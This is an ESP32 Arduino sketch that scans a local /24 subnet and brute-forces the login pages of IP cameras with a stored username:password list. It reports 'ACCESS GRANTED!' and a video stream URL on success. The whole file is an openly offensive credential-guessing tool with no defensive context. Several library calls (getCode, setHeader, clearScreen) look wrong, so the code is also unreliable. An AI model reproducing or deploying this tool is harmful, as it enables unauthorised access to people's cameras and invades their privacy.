#include <WiFi.h>
#include <HTTPClient.h>
#include <TFT_eSPI.h>
#include <FS.h>
#include <SPIFFS.h>

// --- CONFIGURATION ---
const char* ssid = "YOUR_WIFI_SSID";
const char* password = "YOUR_WIFI_PASSWORD";

// Target IP Range (Adjust based on your network)
#define START_IP 1
#define END_IP 254

// Common Camera Login Endpoints
const char* loginEndpoints[] = {
    "/login.cgi",
    "/index.html",
    "/cgi-bin/nphAuth.cgi",
    "/ISAPI/Security/users" // Hikvision/Dahua often use ISAPI
};
int numEndpoints = sizeof(loginEndpoints) / sizeof(loginEndpoints[0]);

// --- GLOBALS ---
TFT_eSPI tft = TFT_eSPI();
File credFile;
String credsList; // Format: "user:pass\nuser:pass\n"
bool scanComplete = false;

void setup() {
    Serial.begin(115200);

    // Initialize Screen
    tft.begin();
    tft.setRotation(1);
    tft.fillScreen(TFT_BLACK);
    tft.setTextColor(TFT_WHITE);
    tft.setTextSize(2);

    tft.println("Initializing...");

    // Load Credentials from SPIFFS
    if (!SPIFFS.begin(true)) {
        tft.println("SPIFFS Failed!");
        while(1) delay(1000);
    }

    if (SPIFFS.exists("/creds.txt")) {
        credFile = SPIFFS.open("/creds.txt", "r");
        if (credFile) {
            String line;
            while (credFile.available()) {
                line = credFile.readStringUntil('\n');
                line.trim();
                if (line.length() > 0) {
                    credsList += line + "\n";
                }
            }
            credFile.close();

            // Count how many creds we loaded
            int count = 0;
            for (int i = 0; i < credsList.length(); i++) {
                if (credsList[i] == '\n') count++;
            }

            tft.print("Loaded ");
            tft.print(count);
            tft.println(" Creds.");
        } else {
            tft.println("Could not open creds.txt");
        }
    } else {
        tft.println("No creds.txt found!");
        tft.println("Upload via ESP32 Sketch Data Uploader");
        while(1) delay(1000);
    }

    delay(1000);
    tft.clearScreen();

    // Connect to WiFi
    connectToWiFi();
}

void loop() {
    if (!scanComplete) {
        runScan();
    } else {
        // Idle loop
        delay(1000);
    }
}

void connectToWiFi() {
    tft.println("Connecting to WiFi...");
    WiFi.begin(ssid, password);

    int attempts = 0;
    while (WiFi.status() != WL_CONNECTED && attempts < 30) {
        delay(500);
        tft.print(".");
        attempts++;
    }

    if (WiFi.status() == WL_CONNECTED) {
        tft.println(" Connected!");
        tft.print("IP: ");
        tft.println(WiFi.localIP());
        delay(1000);
        tft.clearScreen();
    } else {
        tft.println(" WiFi Failed!");
        while(1) delay(1000);
    }
}

void runScan() {
    tft.setCursor(0, 0);
    tft.println("Scanning Network...");

    bool foundAny = false;

    for (int i = START_IP; i <= END_IP; i++) {
        String ipStr = "192.168.1." + String(i);

        // Update progress
        tft.setCursor(0, 20);
        tft.print("Scanning: " + ipStr);

        if (isAlive(ipStr)) {
            foundAny = true;
            tft.setCursor(0, 40);
            tft.print("Found: " + ipStr);

            // Try to login with all creds
            if (tryLogin(ipStr)) {
                tft.setCursor(0, 60);
                tft.println("ACCESS GRANTED!");
                tft.setCursor(0, 80);
                tft.print("Stream: http://" + ipStr + "/mjpg");

                scanComplete = true;
                return;
            }
        }
    }

    if (!foundAny) {
        tft.setCursor(0, 40);
        tft.println("No devices found.");
    }

    scanComplete = true;
}

bool isAlive(String ip) {
    WiFiClient client;
    HTTPClient http;

    // Try to get root page
    http.begin(client, "http://" + ip + "/");
    int httpResponseCode = http.getCode();
    http.end();

    // If we got any response, it's alive
    return httpResponseCode > 0;
}

bool tryLogin(String ip) {
    WiFiClient client;
    HTTPClient http;

    String credList = credsList;
    int lastPos = 0;
    int pos = credList.indexOf('\n');

    while (pos != -1) {
        String credPair = credList.substring(lastPos, pos);
        lastPos = pos + 1;
        pos = credList.indexOf('\n', lastPos);

        // Split username and password by ':'
        int colonPos = credPair.indexOf(':');
        if (colonPos == -1) continue; // Skip malformed lines

        String username = credPair.substring(0, colonPos);
        String password = credPair.substring(colonPos + 1);

        // Try each endpoint
        for (int e = 0; e < numEndpoints; e++) {
            String url = "http://" + ip + loginEndpoints[e];

            // Construct payload based on common formats
            // Most CGI logins use: username=xxx&password=yyy
            String payload = "username=" + username + "&password=" + password;

            http.begin(client, url);
            http.setHeader("Content-Type", "application/x-www-form-urlencoded");

            int code = http.POST(payload);

            // Check for success
            // 200 OK usually means success for simple cams
            // 302 Redirect often means "redirect to dashboard" (success)
            if (code == 200 || code == 302) {
                String response = http.getString();

                // Heuristic: If 'login' is NOT in the response, we likely succeeded
                // Or if we see 'dashboard', 'video', 'stream'
                if (response.indexOf("login") < 0 ||
                    response.indexOf("dashboard") >= 0 ||
                    response.indexOf("video") >= 0) {

                    http.end();
                    return true;
                }
            }

            http.end();
        }
    }

    return false;
}